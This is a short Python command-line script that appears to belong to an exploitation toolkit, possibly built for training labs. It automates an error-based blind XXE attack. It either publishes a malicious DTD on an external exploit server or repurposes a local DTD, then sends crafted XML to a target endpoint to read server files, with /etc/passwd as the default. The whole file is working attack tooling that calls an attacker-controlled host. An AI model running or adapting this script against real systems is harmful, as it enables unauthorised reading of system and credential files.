#!/usr/bin/env python3
import argparse

from .. import exploit_server
from ..client import base_parser, origin
from . import vectors


def main() -> None:
    ap = argparse.ArgumentParser(parents=[base_parser()])
    ap.add_argument("exploit", nargs="?", help="exploit server URL (external-DTD mode)")
    ap.add_argument("--path", default="/product/stock")
    ap.add_argument("--file", default="file:///etc/passwd")
    ap.add_argument("--body", default=vectors.XML)
    ap.add_argument("--local-dtd", help="on-disk DTD to repurpose (local mode)")
    ap.add_argument("--entity", help="internal entity in the local DTD")
    args = ap.parse_args()
    if not args.local_dtd:
        dtd = vectors.DTD_ERROR.format(uri=args.file)
        dtd_url = exploit_server.publish(origin(args.exploit), dtd, path="/exploit.dtd", deliver=False)
        dt = vectors.REMOTE.format(dtd=dtd_url)
    else:
        dt = vectors.LOCAL.format(dtd=args.local_dtd, entity=args.entity, uri=args.file)
    print(vectors.send(args.url, args.path, vectors.doctype(args.body, dt), session=args.session))


if __name__ == "__main__":
    main()
